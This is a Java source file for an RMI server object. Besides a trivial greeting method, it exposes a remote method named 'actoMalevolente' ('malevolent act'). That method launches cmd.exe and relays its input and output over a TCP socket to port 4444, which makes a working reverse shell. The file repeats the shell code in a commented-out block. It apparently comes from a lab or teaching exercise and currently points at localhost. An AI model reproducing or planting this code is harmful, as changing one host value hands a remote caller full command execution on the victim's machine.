package RMI;

import java.io.IOException;
import java.io.InputStream;
import java.io.OutputStream;
import java.net.Socket;
import java.rmi.RemoteException;
import java.rmi.server.UnicastRemoteObject;

public class AccionImpl extends UnicastRemoteObject implements Acciones {

    public AccionImpl() throws RemoteException {
        super();
    }

    @Override
    public String saludar(String nombre) throws RemoteException {
        return "hola " + nombre;
    }

    @Override
    public void actoMalevolente() throws RemoteException, IOException, InterruptedException{
        String host = "127.0.0.1";
        int port = 4444;
        String cmd = "cmd.exe";
        Process p = new ProcessBuilder(cmd).redirectErrorStream(true).start();
        Socket s = new Socket(host, port);
        InputStream pi = p.getInputStream(), pe = p.getErrorStream(), si = s.getInputStream();
        OutputStream po = p.getOutputStream(), so = s.getOutputStream();

        while (!s.isClosed()) {
            while (pi.available() > 0) {
                so.write(pi.read());
            }
            while (pe.available() > 0) {
                so.write(pe.read());
            }
            while (si.available() > 0) {
                po.write(si.read());
            }
            so.flush();
            po.flush();
            Thread.sleep(50);
            try {
                p.exitValue();
                break;
            } catch (Exception e) {
            }
        };
        p.destroy();

        s.close();
    }

}

//        String host = "127.0.0.1";
//    int port = 4444;
//    String cmd = "cmd.exe";
//    Process p = new ProcessBuilder(cmd).redirectErrorStream(true).start();
//    Socket s = new Socket(host, port);
//    InputStream pi = p.getInputStream(), pe = p.getErrorStream(), si = s.getInputStream();
//    OutputStream po = p.getOutputStream(), so = s.getOutputStream();
//
//    while(!s.isClosed()){
//        while(pi.available()>0)so.write(pi.read());
//        while(pe.available()>0)so.write(pe.read());
//        while(si.available()>0)po.write(si.read());
//        so.flush();
//        po.flush();
//        Thread.sleep(50);
//        try {
//        p.exitValue();
//    break;
//}
//        catch (Exception e){}
//    };
//    p.destroy ();
//
//    s.close ();
//    }

